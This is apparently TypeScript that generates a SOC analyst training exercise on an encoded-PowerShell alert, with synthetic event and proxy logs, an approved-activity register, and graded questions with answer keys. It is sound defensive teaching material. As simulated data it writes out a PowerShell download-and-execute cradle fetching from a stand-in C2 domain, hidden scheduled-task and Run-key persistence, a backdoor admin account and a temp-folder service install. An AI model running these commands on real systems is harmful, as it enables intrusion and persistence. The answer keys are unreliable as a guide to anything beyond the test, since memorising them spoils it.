/**
 * Windows 1 (review 3): an encoded-PowerShell alert. Exhibit A is a SIEM table of Windows events from the workstation
 * and a server, Exhibit C the web proxy log, and the reference exhibit is the register of approved administrative
 * activity (the Intune management script that runs encoded PowerShell, SCCM, backups, the service desk's tickets).
 *
 * Kinds, with the same title, intro, context and task list:
 *  - plain: Word starts hidden, encoded PowerShell that downloads a script from an external domain, which sets up
 *    persistence (a scheduled task or a Run key), creates a backdoor admin account, and moves to a server (type 3 logon,
 *    special privileges, a new service). The register's activities appear too, as false positives;
 *  - benign (L2 about 10%, L3 about 17%): the only encoded PowerShell is the Intune script, fetching from the approved
 *    repository and creating its documented task; the new account is a ticketed starter (BN-1);
 *  - gap (L3): plain, but script block and Sysmon DNS logging are not enabled on the workstation, so Exhibit A has no
 *    record of what the encoded command fetched: the proxy log fills the gap (AN-2).
 * In a Mixed chain the segment is always plain. The solver re-derives every key from the three exhibits.
 */
import { DIFFICULTY } from '../../difficulty';
import { cells } from '../../engines/log';
import { BENIGN_DOMAINS, EXT_DOMAINS, PRIVATE_NETS, distinct, username } from '../../engines/pools';
import { drawBaseTime, dt, iso, MIN, SEC } from '../../engines/time';
import type { Streams } from '../../rng';
import { bestDisposition, classifyTriage, type TriageId } from '../../rules/triage';
import { choiceByLabel, optionByText } from '../../solverView';
import { table } from '../../text';
import type { Artifact, CoreFacts, Level, PbqSegment, PbqTemplate, SolverResult, SolverView, Task } from '../../types';
import { ev, referenceExhibit, rowsTask, single, type Opt } from '../helpers';

type Kind = 'plain' | 'benign' | 'gap';
interface Facts {
  level: Level; org: string; kind: Kind; ws: string; wsIp: string; user: string; target: string; c2: string; newAcct: string; persist: 'task' | 'runkey';
  base: number; offset: number; proxy: boolean; ticket: string; hire: string; svc: string; acctFirst: boolean; net: string; others: string[]; refFirst: boolean;
}

const B64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA';
const B64_MGMT = 'JABwAD0AJwBDADoAXABQAHIAbwBnAHIAYQBtAEQAYQB0AGEAXABDAG8AcgBwACcAOwBpAHcAcgA=';
const REPO = 'swrepo.corp.example';
const ORGS = ['Brightwater Credit Union', 'Northwind Health', 'Hollis Manufacturing'];
const IME = 'C:\\Program Files (x86)\\Microsoft Intune Management Extension\\AgentExecutor.exe';

function drawFacts(r: Streams, level: Level, core?: CoreFacts): Facts {
  const f = r.facts;
  const kind: Kind = core || level === 1 ? 'plain' : level === 2 ? (f.chance(0.1) ? 'benign' : 'plain') : f.weighted<Kind>([['benign', 0.17], ['gap', 0.3], ['plain', 0.53]]);
  const net = core ? core.internalNet.replace(/\.0\/24$/, '') : f.pick(PRIVATE_NETS);
  const names = distinct(5, () => username(f)).filter((x) => x !== core?.users[0].name).slice(0, 4);
  return {
    level, org: core?.org ?? f.pick(ORGS), kind,
    ws: core?.users[0].host ?? `WS-${f.pick(['FIN', 'HR', 'OPS', 'SAL'])}-${String(f.int(1, 99)).padStart(3, '0')}`, wsIp: core?.users[0].ip ?? `${net}.${f.int(20, 200)}`,
    user: core?.users[0].name ?? names[0], target: `SRV-${f.pick(['FS', 'APP', 'SQL'])}-0${f.int(1, 9)}`, c2: core?.c2Domain ?? f.pick(EXT_DOMAINS),
    newAcct: f.pick(['support_adm', 'it_svc2', 'helpdesk01', 'backup_adm']), persist: f.chance(0.5) ? 'task' : 'runkey',
    base: core?.baseTime ?? drawBaseTime(f), proxy: !core, offset: level === 3 ? f.pick([60, 120, -300]) : 0, ticket: `REQ-${f.int(10000, 99999)}`, hire: names[1],
    svc: f.pick(['svcupd', 'wupdsvc', 'syncsrv']), acctFirst: f.chance(0.5), net, others: [names[2], names[3]], refFirst: level >= 2 && f.chance(0.25),
  };
}

const head = (d: string) => { const p = d.split(' | '); return /^New process/.test(p[0]) ? `${p[0]} (${p[1]})` : p[0]; };
interface E { t: number; seq: number; host: string; ch: string; id: number; user: string; detail: string; role: string }

const CLASS = [
  { id: 'c-persist', text: 'Attacker persistence' },
  { id: 'c-lateral', text: 'Attacker lateral movement' },
  { id: 'c-doc', text: 'Documented in the register' },
  { id: 'c-exec', text: 'Initial malicious execution' },
];
const NEXT: { id: TriageId; text: string }[] = [
  { id: 'close-fp', text: 'Close as a false positive with the register entries cited, then tune it' },
  { id: 'escalate-contain', text: 'Escalate as an incident and isolate the workstation and the server with EDR' },
  { id: 'close-no-note', text: 'Close without a note, because PowerShell is a signed part of Windows itself' },
  { id: 'disable-rule', text: 'Disable the detection rule, because management agents trigger it every day' },
  { id: 'suppress-host', text: 'Suppress all encoded-PowerShell alerts from this workstation for the next month' },
  { id: 'keep-open', text: 'Keep the alert open and wait for the proxy to block a second download first' },
];
const NEXT_WHY: Record<TriageId, (b: boolean) => string> = {
  'close-fp': (b) => (b ? 'Correct (BN-1, BN-3): every flagged event matches a register entry within its scope.' : 'Violates BN-3: the Word-to-PowerShell chain and what followed are in no register entry.'),
  'escalate-contain': (b) => (b ? 'Violates BN-4: isolating hosts for documented management activity disrupts them and fixes nothing.' : 'Correct (BN-3, IR-1, IR-3): an active intrusion with persistence and lateral movement; isolation stops it and keeps memory.'),
  'close-no-note': (b) => (b ? 'Violates BN-1: a false positive is closed with the register entries cited.' : 'Violates BN-3: a signed binary can run malicious commands.'),
  'disable-rule': (b) => (b ? 'Violates BN-2: tune for the Intune script; disabling the rule blinds the SOC.' : 'Violates BN-5: the alert caught a real intrusion; disabling it hides the next one.'),
  'suppress-host': (b) => (b ? 'Violates BN-2: suppressing the workstation hides misuse too; exclude the documented script only.' : 'Violates BN-5: suppressing the workstation hides an active compromise.'),
  'keep-open': (b) => (b ? 'Violates BN-1: the register already explains every flagged event.' : 'Violates BN-3: the attacker already has persistence and a foothold on the server.'),
  tune: () => 'Tuning alone leaves the finding unresolved.',
};
const GAP_TEXT = {
  proxy: 'The proxy log is an independent record of what the encoded command fetched',
  nothing: 'Nothing was fetched, because Exhibit A has no script block for that command',
  decode: 'The encoded string alone proves which domain it contacted, so no other log is needed',
  dns: 'The workstation\u2019s DNS events prove that it resolved no external domain at all',
  unknown: 'What it fetched cannot be known, because the endpoint did not log the script block',
  word: 'Word fetched the payload itself, since the PowerShell process made no requests',
} as const;

function build(fa: Facts, r: Streams, level: Level): PbqSegment {
  const n = r.noise; const o = r.order;
  const k = DIFFICULTY[level];
  const kind = fa.kind; const benign = kind === 'benign'; const gap = kind === 'gap';
  const [lo, hi] = k.targets.logLines;
  const goal = level === 1 ? n.int(lo + 2, hi - 3) : level === 2 ? n.int(lo + 6, hi - 4) : n.int(lo + 14, hi - 4);
  const E: E[] = [];
  let seq = 0;
  let t = fa.base;
  const add = (dtSec: number, host: string, ch: string, id: number, user: string, detail: string, role: string) => { t += dtSec * SEC; E.push({ t, seq: seq++, host, ch, id, user, detail, role }); };
  const push = (time: number, host: string, ch: string, id: number, user: string, detail: string, role: string) => E.push({ t: time, seq: seq++, host, ch, id, user, detail, role });
  const tAt = (min: number) => fa.base + min * MIN + n.int(0, 59) * SEC;
  // The Intune management script: encoded PowerShell as SYSTEM from the agent, fetching from the approved repository and
  // creating its documented task. In every kind (in benign PBQs it is what the alert fired on).
  const mt = tAt(benign ? 0 : n.int(-55, -15));
  push(mt, fa.ws, 'Security', 4688, 'SYSTEM', `New process: powershell.exe | Parent: AgentExecutor.exe | Cmd: powershell.exe -NoProfile -enc ${B64_MGMT}...`, 'mgmt');
  push(mt + 2 * SEC, fa.ws, 'PowerShell', 4104, 'SYSTEM', `ScriptBlock: Invoke-WebRequest https://${REPO}/inventory/refresh.ps1 -OutFile $p\\refresh.ps1`, 'mgmt-sb');
  push(mt + 40 * SEC, fa.ws, 'Security', 4698, 'SYSTEM', 'Task created: \\Corp\\InventoryRefresh | Action: powershell.exe -File C:\\ProgramData\\Corp\\refresh.ps1', 'mgmt-task');
  push(tAt(n.int(-50, 40)), fa.ws, 'Security', 4688, fa.user, 'New process: msedge.exe | Parent: explorer.exe', 'edge');
  push(tAt(n.int(-50, 40)), fa.target, 'Security', 4624, 'svc_sql', `Logon type 3 | Source: SRV-APP-0${n.int(1, 4)}`, 'sql');
  if (benign) push(tAt(n.int(-30, 30)), fa.ws, 'Security', 4688, fa.user, `New process: WINWORD.EXE | Parent: explorer.exe | Cmd: WINWORD.EXE /n ${n.pick(['Q3_Budget.docx', 'Minutes_0412.docx', 'Rota_May.docx'])}`, 'open-doc');
  if (!benign) {
    add(0, fa.ws, 'Security', 4688, fa.user, 'New process: WINWORD.EXE | Parent: explorer.exe | Cmd: WINWORD.EXE /n Invoice_0412.docm', 'open-doc');
    add(n.int(20, 60), fa.ws, 'Security', 4688, fa.user, `New process: powershell.exe | Parent: WINWORD.EXE | Cmd: powershell.exe -nop -w hidden -enc ${B64}...`, 'exec');
    if (!gap) {
      add(n.int(1, 4), fa.ws, 'PowerShell', 4104, fa.user, `ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('http://${fa.c2}/s.ps1')`, 'download');
      add(n.int(0, 1), fa.ws, 'Sysmon', 22, fa.user, `DNS query: ${fa.c2} | Image: powershell.exe`, 'dns-c2');
    } else t += n.int(2, 5) * SEC;
    const persist = () => {
      if (fa.persist === 'task') add(n.int(30, 90), fa.ws, 'Security', 4698, fa.user, 'Task created: \\Microsoft\\Windows\\UpdateCheck | Action: powershell.exe -w hidden -f C:\\Users\\Public\\upd.ps1', 'persist');
      else add(n.int(30, 90), fa.ws, 'Sysmon', 13, fa.user, 'Registry value set: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SyncHelper = powershell.exe -w hidden -f C:\\Users\\Public\\upd.ps1', 'persist');
    };
    const account = () => {
      add(n.int(60, 180), fa.ws, 'Security', 4720, fa.user, `Account created: ${fa.newAcct}`, 'account');
      add(n.int(2, 10), fa.ws, 'Security', 4732, fa.user, `Member added: ${fa.newAcct} | Group: Administrators`, 'group');
    };
    if (fa.acctFirst) { account(); persist(); } else { persist(); account(); }
    add(n.int(120, 400), fa.target, 'Security', 4624, fa.user, `Logon type 3 | Source: ${fa.wsIp} (${fa.ws})`, 'lateral');
    add(0, fa.target, 'Security', 4672, fa.user, 'Special privileges assigned to new logon', 'priv');
    add(n.int(5, 20), fa.target, 'System', 7045, 'SYSTEM', `Service installed: ${fa.svc} | Path: C:\\Windows\\Temp\\${fa.svc}.exe | Start: demand`, 'service');
  }
  // Documented activity in every kind: the SCCM inventory script, backup logons, the ticketed new starter.
  push(tAt(n.int(-30, 30)), fa.ws, 'Security', 4688, 'SYSTEM', 'New process: powershell.exe | Parent: CcmExec.exe | Cmd: powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\SystemTemp\\inventory.ps1', 'fp-sccm');
  push(tAt(n.int(-40, 40)), fa.target, 'Security', 4624, 'svc_backup', 'Logon type 3 | Source: SRV-BKP-01', 'fp-backup');
  push(tAt(n.int(-50, -10)), 'WS-IT-004', 'Security', 4720, 'helpdesk.ops', `Account created: ${fa.hire}`, 'fp-helpdesk');
  // Browser DNS lookups of benign domains, at least as long as the C2 domain where possible.
  const longEnough = BENIGN_DOMAINS.filter((d) => d.length >= fa.c2.length && d !== fa.c2);
  const benignDoms = n.sample(longEnough.length >= 3 ? longEnough : BENIGN_DOMAINS.filter((d) => d !== fa.c2), 3);
  const dnsImage = benignDoms.map(() => n.pick(['msedge.exe', 'Teams.exe', 'OUTLOOK.EXE']));
  if (!gap) benignDoms.forEach((d, i) => push(tAt(n.int(-60, 60)), fa.ws, 'Sysmon', 22, fa.user, `DNS query: ${d} | Image: ${dnsImage[i]}`, 'dns-benign'));
  while (E.length < goal) {
    const c = n.int(0, 5);
    if (c === 0) push(tAt(n.int(-60, 60)), fa.ws, 'Security', 4624, fa.user, 'Logon type 2 | Source: local console', 'noise');
    else if (c === 1) push(tAt(n.int(-60, 60)), fa.target, 'Security', 4624, n.pick(['svc_sql', 'svc_web']), `Logon type 3 | Source: SRV-APP-0${n.int(1, 4)}`, 'noise');
    else if (c === 2) push(tAt(n.int(-60, 60)), fa.target, 'Security', 4634, n.pick(['svc_sql', 'svc_web', 'svc_backup']), 'Logoff | Logon type 3', 'noise');
    else if (c === 3) push(tAt(n.int(-60, 60)), fa.ws, 'Security', 4688, fa.user, `New process: ${n.pick(['OUTLOOK.EXE', 'msedge.exe', 'Teams.exe', 'EXCEL.EXE'])} | Parent: explorer.exe`, 'noise');
    else push(tAt(n.int(-60, 60)), n.pick([fa.ws, fa.target]), 'Security', 4688, 'SYSTEM', `New process: ${n.pick(['svchost.exe', 'WmiPrvSE.exe', 'MsMpEng.exe', 'TrustedInstaller.exe'])} | Parent: services.exe`, 'noise');
  }
  E.sort((a, b) => a.t - b.t || a.seq - b.seq);
  // At L3 the server forwards local time with an offset (labeled); the workstation logs UTC.
  const stamp = (e: E) => (fa.offset && e.host === fa.target ? iso(e.t, fa.offset) : fa.offset ? iso(e.t) : dt(e.t));
  const A: Artifact = { id: 'A', kind: 'table', ordered: false, title: fa.offset ? `SIEM: Windows events (workstations in UTC; ${fa.target} in local time, offset shown)` : 'SIEM: Windows events from workstations and servers (times UTC)', source: 'SIEM table (Windows event logs)',
    lines: table(['time', 'host', 'channel', 'EventID', 'user', 'detail'], E.map((e) => [stamp(e), e.host, e.ch, String(e.id), e.user, e.detail])) };

  // Proxy log: the workstation's downloads (the payload from the external domain, the Intune script from the
  // repository, browsing) and other clients' traffic.
  interface Px { t: number; line: string; role: string }
  const P: Px[] = [];
  const px = (tt: number, ip: string, user: string, method: string, url: string, status: number, bytes: number, ua: string, role: string) => P.push({ t: tt, role, line: `${iso(tt)} client=${ip} user=${user} ${method} ${url} status=${status} bytes=${bytes} ua="${ua}"` });
  benignDoms.forEach((d, i) => px(tAt(n.int(-60, 60)), fa.wsIp, fa.user, 'GET', `https://${d}/${n.pick(['favicon.ico', 'api/v1/status', 'static/app.js'])}`, 200, n.int(500, 9000), dnsImage[i] === 'Teams.exe' ? 'Teams/1.7' : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/129.0', 'web'));
  const ex = E.find((e) => e.role === 'exec');
  if (ex) px(ex.t + n.int(2, 4) * SEC, fa.wsIp, fa.user, 'GET', `http://${fa.c2}/s.ps1`, 200, n.int(3000, 9000), 'Mozilla/5.0 (Windows NT; Windows NT 10.0) WindowsPowerShell/5.1', 'c2');
  px(mt + 3 * SEC, fa.wsIp, `${fa.ws}$`, 'GET', `https://${REPO}/inventory/refresh.ps1`, 200, n.int(2000, 6000), 'Mozilla/5.0 (Windows NT; Windows NT 10.0) WindowsPowerShell/5.1', 'repo');
  benignDoms.forEach((d, i) => px(tAt(n.int(-60, 60)), fa.wsIp, fa.user, 'GET', `https://${d}/`, 200, n.int(20000, 400000), dnsImage[i] === 'Teams.exe' ? 'Teams/1.7' : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/129.0', 'web'));
  const others = distinct(4, () => `${fa.net}.${n.int(20, 250)}`).filter((x) => x !== fa.wsIp);
  const otherDom = n.pick(BENIGN_DOMAINS.filter((d) => d !== fa.c2 && !benignDoms.includes(d)));
  px(tAt(n.int(-60, 60)), n.pick(others), n.pick(fa.others), 'GET', `https://${otherDom}/`, 200, n.int(20000, 400000), 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/129.0', 'other');
  while (P.length < (level === 1 ? 10 : level === 2 ? 14 : 16)) px(tAt(n.int(-60, 60)), n.pick(others), n.pick(fa.others), 'GET', `https://${n.pick(BENIGN_DOMAINS.filter((d) => d !== fa.c2))}/`, 200, n.int(20000, 400000), 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edg/129.0', 'other');
  P.sort((a, b) => a.t - b.t);
  const C: Artifact = { id: '', kind: 'log', title: 'Web proxy log (UTC)', source: 'Forward proxy', lines: P.map((x) => x.line) };

  // The register of approved administrative activity.
  const reg: string[][] = [
    ['Intune management scripts', `AgentExecutor.exe runs encoded PowerShell as SYSTEM; fetches only from ${REPO}; creates \\Corp\\InventoryRefresh`, 'all workstations'],
    ['SCCM client', 'CcmExec.exe runs C:\\Windows\\CCM\\SystemTemp\\inventory.ps1 as SYSTEM every hour', 'all workstations'],
    ['Backups', 'svc_backup logs on to file and app servers from SRV-BKP-01 (type 3)', 'file and app servers'],
    ['Service desk', `${fa.ticket}: create account ${fa.hire} (new starter), requested by HR`, 'WS-IT-004'],
    ['Remote support tool (retired)', 'ScreenAssist sessions; withdrawn, no longer approved', 'none'],
  ];
  if (gap) reg.push(['Logging rollout', 'Script block logging (4104) and Sysmon DNS events: servers only; workstations next quarter', 'servers']);
  const R = referenceExhibit({ id: '', title: 'Approved administrative activity this week', source: 'IT operations register', columns: ['Activity', 'Details', 'Where'], rows: n.shuffle(reg) });
  // In a Mixed chain (always plain kind) the proxy log is left out to keep the chain within its exhibit limit: the
  // script block and Sysmon DNS events in Exhibit A carry the IOC.
  const arts = fa.proxy ? (fa.refFirst ? [A, R, C] : [A, C, R]) : [A, R];
  arts.forEach((a, i) => { a.id = 'ABC'[i]; });
  if (!fa.proxy) C.id = '';
  const RI = R.id; const CI = C.id;
  const L = (role: string) => E.findIndex((e) => e.role === role) + 3;
  const Ev = (role: string) => E.find((e) => e.role === role);
  const rL = (re: RegExp) => R.lines.flatMap((l, i) => (i >= 2 && re.test(l) ? [i + 1] : []));
  const cL = (role: string) => P.flatMap((x, i) => (x.role === role ? [i + 1] : []));
  const evC = (role: string) => (fa.proxy ? [ev(CI, cL(role))] : []);
  const nOpts = level >= 2 ? 6 : 4;
  const tag = { topic: 'windows' as const };
  const tasks: Task[] = [];
  const mgmtRef = rL(/^Intune management/);
  const desc = (e: E) => `${e.id} on ${e.host} by ${e.user}: ${e.id === 4720 ? 'Account created' : head(e.detail)}`;

  // 1. initial execution (anchor)
  const xOpts: Opt[] = [
    ...(!benign ? [{ id: 'x-exec', text: `Line ${L('exec')}: PowerShell started by Word`, why: 'Correct: an Office application spawning hidden, encoded PowerShell is the malicious execution; no register entry covers it.' },
      ] : []),
    { id: 'x-doc', text: `Line ${L('open-doc')}: Word started by the user from explorer.exe`, why: benign ? 'The user opened an ordinary document; Word started nothing afterwards.' : 'WINWORD.EXE is the program the user opened; the macro\u2019s first visible action is the hidden PowerShell it starts.' },
    { id: 'x-edge', text: `Line ${L('edge')}: msedge.exe started by the user from explorer.exe`, why: 'The browser started from the desktop shell is ordinary user activity.' },
    { id: 'x-none', text: 'None of them', why: benign ? `Correct (BN-1): the only encoded PowerShell is the Intune script, which the register documents (agent, SYSTEM, ${REPO}).` : `Line ${L('exec')} is PowerShell started by Word, which no register entry covers.` },
    { id: 'x-mgmt', text: `Line ${L('mgmt')}: PowerShell started by the Intune agent`, why: `The Intune agent runs encoded PowerShell as SYSTEM and fetches only from ${REPO}, as the register documents.` },
    { id: 'x-sccm', text: `Line ${L('fp-sccm')}: PowerShell started by the CcmExec.exe agent`, why: 'The SCCM client runs its documented inventory script hourly as SYSTEM.' },
    { id: 'x-task', text: `Line ${L('mgmt-task')}: scheduled task created by SYSTEM`, why: 'The \\Corp\\InventoryRefresh task is the one the register says the Intune script creates.' },
  ];
  const xKey = benign ? 'x-none' : 'x-exec';
  tasks.push(single({ ...tag, id: 'exec', exhibitRefs: ['A', RI], concept: 'encoded-powershell', rules: benign ? ['BN-1', 'BN-3'] : ['BN-3'],
    prompt: 'Which event in Exhibit A, if any, shows the first malicious process?',
    options: o.shuffle([xOpts.find((x) => x.id === xKey)!, ...o.shuffle(xOpts.filter((x) => x.id !== xKey))].slice(0, nOpts)), correct: xKey,
    reason: benign ? `The alert fired on encoded PowerShell started by AgentExecutor.exe as SYSTEM, which fetched from ${REPO} and created \\Corp\\InventoryRefresh: exactly the Intune entry in Exhibit ${RI}.` : `4688 shows powershell.exe with -nop -w hidden -enc started by WINWORD.EXE. Office spawning hidden, encoded PowerShell is the classic macro execution chain; the encoded PowerShell from AgentExecutor.exe and CcmExec.exe is documented in Exhibit ${RI}.`,
    takeaway: 'Encoded PowerShell is judged by its parent, account and destination, not by the encoding.',
    hints: ['Look at the Parent field of each PowerShell process creation.', `Compare each with the register in Exhibit ${RI}.`],
    evidence: benign ? [ev('A', [L('mgmt'), L('mgmt-sb')]), ev(RI, mgmtRef)] : [ev('A', [L('exec')]), ev(RI, [...mgmtRef, ...rL(/^SCCM client/)])], plausible: [benign ? 'x-mgmt' : 'x-mgmt'] }, o));

  // 2. gap (L3 anchor 2)
  if (gap) {
    const gWhy: Record<keyof typeof GAP_TEXT, string> = {
      proxy: `Correct (AN-2): the register says script block and DNS logging cover servers only, so Exhibit A cannot show the download; the proxy saw the workstation fetch a script with a PowerShell user agent seconds after the encoded command started.`,
      nothing: 'Violates AN-1: no script block was logged because logging is not enabled there, not because nothing ran.',
      decode: 'The encoded string is truncated in the event; the proxy log is the record of what it actually contacted.',
      dns: 'Violates AN-1: Sysmon DNS events are not collected from workstations, so their absence proves nothing.',
      unknown: 'Violates AN-2: an independent record of the same period, the proxy log, shows the request.',
      word: 'The request carries a PowerShell user agent, a few seconds after PowerShell started.',
    };
    tasks.push(single({ ...tag, id: 'gap', exhibitRefs: ['A', CI, RI], concept: 'collection-gap', rules: ['AN-1', 'AN-2'],
      prompt: 'Exhibit A has no script block or DNS event for the encoded command. Which statement is best supported?',
      options: o.shuffle((Object.keys(GAP_TEXT) as (keyof typeof GAP_TEXT)[]).map((id) => ({ id: `g-${id}`, text: GAP_TEXT[id], why: gWhy[id] }))), correct: 'g-proxy',
      reason: `Script block (4104) and Sysmon DNS logging are servers-only (Exhibit ${RI}), so their absence on ${fa.ws} is a collection gap. The proxy log records the same moment independently: ${fa.wsIp} fetched a script with a WindowsPowerShell user agent right after the encoded command started.`,
      takeaway: 'Fill an endpoint logging gap from an independent source that saw the same activity.',
      hints: [`Which logging does Exhibit ${RI} say the workstations lack?`, `What does Exhibit ${CI} show from ${fa.wsIp} at that moment?`],
      evidence: [ev('A', [L('exec')]), ev(CI, cL('c2')), ev(RI, rL(/^Logging rollout/))], plausible: ['g-unknown', 'g-nothing'] }, o));
  }

  // 3. IOC to block
  const iOpts: Opt[] = [
    ...(!benign ? [{ id: 'i-c2', text: fa.c2, why: gap ? `Correct: the proxy log shows ${fa.wsIp} fetching s.ps1 from ${fa.c2} with a PowerShell user agent seconds after the encoded command started.` : `Correct: the 4104 script block downloads s.ps1 from ${fa.c2}${fa.proxy ? ', and the proxy log shows the fetch' : ''}.` }] : []),
    { id: 'i-none', text: 'None of them', why: benign ? `Correct (BN-1): the only script download is from ${REPO}, the approved Intune repository; the rest is ordinary browsing.` : `${fa.c2} served the payload that the encoded PowerShell downloaded.` },
    { id: 'i-repo', text: REPO, why: `${REPO} is the approved Intune repository named in the register.` },
    ...benignDoms.map((d, i) => ({ id: `i-dns${i}`, text: d, why: `${d} is ordinary browsing (${dnsImage[i]} traffic); no script was fetched from it.` })),
    ...(!fa.proxy ? [] : [{ id: 'i-other', text: otherDom, why: `${otherDom} was browsed by another client; nothing was fetched from it with PowerShell.` }]),
  ];
  const iKey = benign ? 'i-none' : 'i-c2';
  tasks.push(single({ ...tag, id: 'ioc', exhibitRefs: fa.proxy ? ['A', CI] : ['A'], concept: 'ioc-extraction', prompt: 'Which domain, if any, should be blocked at the proxy?',
    options: o.shuffle([iOpts.find((x) => x.id === iKey)!, ...o.shuffle(iOpts.filter((x) => x.id !== iKey))].slice(0, nOpts)), correct: iKey,
    reason: benign ? `Only the Intune script fetched a script, from ${REPO}, which Exhibit ${RI} approves; nothing needs blocking.` : `${gap ? 'With no script block logged, the proxy log is the record:' : fa.proxy ? 'Event 4104 records the decoded PowerShell, and the proxy log confirms it:' : 'Event 4104 records the decoded PowerShell, and Sysmon logged the DNS query:'} the encoded command fetched http://${fa.c2}/s.ps1. That domain is the payload source to block and hunt for.`,
    takeaway: fa.proxy ? 'Pair what the endpoint ran with what the proxy saw.' : 'Read the decoded script block for the download source.',
    hints: [fa.proxy ? 'Find the requests made with a PowerShell user agent.' : 'Find what the PowerShell script blocks download.', 'Which of them is not the approved repository?'],
    evidence: benign ? [ev('A', [L('mgmt-sb')]), ...evC('repo')] : gap ? [ev('A', [L('exec')]), ...evC('c2')] : [ev('A', fa.proxy ? [L('download')] : [L('download'), L('dns-c2')]), ...evC('c2')], plausible: ['i-repo'] }, o));

  // 4. classify flagged events (dropdown; more rows than distinct answers)
  const clRoles = benign ? ['mgmt', 'mgmt-task', 'fp-sccm', 'fp-helpdesk', 'fp-backup'] : n.shuffle(['persist', 'account', 'lateral', 'service', 'mgmt-task', 'fp-helpdesk', 'fp-backup', 'exec']).slice(0, 5);
  const clRows = clRoles.slice(0, level === 1 ? 4 : 5).map((ro) => Ev(ro)!);
  const clOf = (e: E) => (e.role === 'persist' || e.role === 'account' ? 'c-persist' : e.role === 'lateral' || e.role === 'service' ? 'c-lateral' : e.role === 'exec' ? 'c-exec' : 'c-doc');
  const clWhy = (e: E) => ({
    persist: `${fa.persist === 'task' ? 'A scheduled task' : 'A Run key'} that relaunches the downloaded script survives reboots.`,
    account: `${fa.newAcct} was created by ${fa.user}, not under a ticket, and added to Administrators: a backdoor.`,
    lateral: `A network logon to ${fa.target} from the compromised workstation, followed by a service install.`,
    service: `${fa.svc} installed from C:\\Windows\\Temp on ${fa.target} right after the network logon.`,
    exec: 'Word spawning hidden, encoded PowerShell.',
    mgmt: 'The Intune agent\u2019s encoded PowerShell, as the register documents.',
    'mgmt-task': 'The \\Corp\\InventoryRefresh task that the register says the Intune script creates.',
    'fp-sccm': 'The SCCM inventory script, documented in the register.',
    'fp-helpdesk': `${fa.hire} was created by the service desk under ${fa.ticket}.`,
    'fp-backup': 'svc_backup from SRV-BKP-01, a documented backup logon.',
  } as Record<string, string>)[e.role];
  tasks.push(rowsTask('dropdown', { ...tag, id: 'class', exhibitRefs: ['A', RI], concept: 'persistence',
    prompt: `Classify each flagged event in Exhibit A using the register in Exhibit ${RI}.`, choices: CLASS,
    rows: o.shuffle(clRows).map((e, i) => ({ id: `row-${i}`, label: desc(e), correct: clOf(e), why: clWhy(e) })),
    reason: 'Persistence survives a reboot or gives a way back in; lateral movement reaches another host; documented activity matches a register entry by actor, action and place.',
    takeaway: 'Expect more than one persistence mechanism, and check the register before calling admin activity malicious.',
    hints: ['Which events create something that survives a reboot, or reach another host?', `Which match an entry in Exhibit ${RI}?`],
    evidence: [ev('A', clRows.map((e) => L(e.role))), ev(RI, [...new Set(clRows.flatMap((e) => (e.role === 'fp-helpdesk' ? rL(/^Service desk/) : e.role === 'fp-backup' ? rL(/^Backups/) : e.role.startsWith('mgmt') ? mgmtRef : e.role === 'fp-sccm' ? rL(/^SCCM/) : [])))])],
    plausible: ['c-doc'] }, o));

  // 5. lateral movement
  const lOpts: Opt[] = [
    ...(!benign ? [{ id: 'l-target', text: `${fa.target}, via a network logon and a new service`, why: `Correct: a type 3 logon from ${fa.ws} with special privileges, then 7045 installing ${fa.svc} from C:\\Windows\\Temp.` }] : []),
    { id: 'l-none', text: 'No lateral movement occurred', why: benign ? 'Correct: the only server logons are svc_backup from SRV-BKP-01 and routine service accounts.' : `Events on ${fa.target} show a privileged network logon from the compromised workstation followed by a service install.` },
    { id: 'l-bkp', text: `${fa.target}, via the svc_backup network logon`, why: 'svc_backup logons come from SRV-BKP-01 and are documented backups.' },
    { id: 'l-acct', text: `${fa.target}, via a logon by the new ${fa.newAcct} account`, why: `No event shows ${fa.newAcct} logging on anywhere.` },
    { id: 'l-it', text: `${fa.ws}, via a local console logon`, why: 'A type 2 logon at the console is the user at their own desk.' },
    { id: 'l-hd', text: 'WS-IT-004, via the service desk account', why: 'The service desk only created the ticketed account there.' },
    { id: 'l-sql', text: `${fa.target}, via the svc_sql network logon`, why: 'svc_sql logons come from the application servers and are routine.' },
  ];
  const lKey = benign ? 'l-none' : 'l-target';
  tasks.push(single({ ...tag, id: 'lateral', exhibitRefs: ['A'], concept: 'lateral-movement', prompt: 'Where and how, if at all, did the attacker move laterally?',
    options: o.shuffle([lOpts.find((x) => x.id === lKey)!, ...o.shuffle(lOpts.filter((x) => x.id !== lKey))].slice(0, nOpts)), correct: lKey,
    reason: benign ? `The only network logons on ${fa.target} are svc_backup from SRV-BKP-01 and routine service accounts; no workstation logged on to it.` : `On ${fa.target}, a logon type 3 from ${fa.wsIp} by ${fa.user} gets special privileges (4672), and seconds later 7045 installs ${fa.svc}.exe from a temp folder: remote service creation after an admin network logon.`,
    takeaway: 'Type 3 admin logon followed by 7045 on the same host = remote execution.',
    hints: [`Filter Exhibit A for ${fa.target}.`, 'Which logon is followed by a service install?'],
    evidence: benign ? [ev('A', [L('fp-backup'), L('sql')])] : [ev('A', [L('lateral'), L('service')])], plausible: [benign ? 'l-bkp' : 'l-bkp'] }, o));

  // 6. the account to disable
  const aOpts: Opt[] = [
    ...(!benign ? [{ id: 'a-new', text: fa.newAcct, why: `Correct: ${fa.user} created ${fa.newAcct} without a ticket and added it to Administrators.` }] : []),
    { id: 'a-none', text: 'None of them', why: benign ? `Correct (BN-1): the only new account, ${fa.hire}, was created by the service desk under ${fa.ticket}.` : `${fa.newAcct} is an unticketed admin account created by the compromised user.` },
    { id: 'a-hire', text: fa.hire, why: `${fa.hire} is the new starter created under ${fa.ticket}.` },
    { id: 'a-bkp', text: 'svc_backup', why: 'svc_backup only makes its documented backup logons.' },
    { id: 'a-hd', text: 'helpdesk.ops', why: 'helpdesk.ops created the ticketed account, as the register documents.' },
    { id: 'a-sql', text: 'svc_sql', why: 'svc_sql only makes routine service logons.' },
    { id: 'a-user', text: fa.user, why: `${fa.user} is the workstation\u2019s existing user; no event creates it.` },
  ];
  const aKey = benign ? 'a-none' : 'a-new';
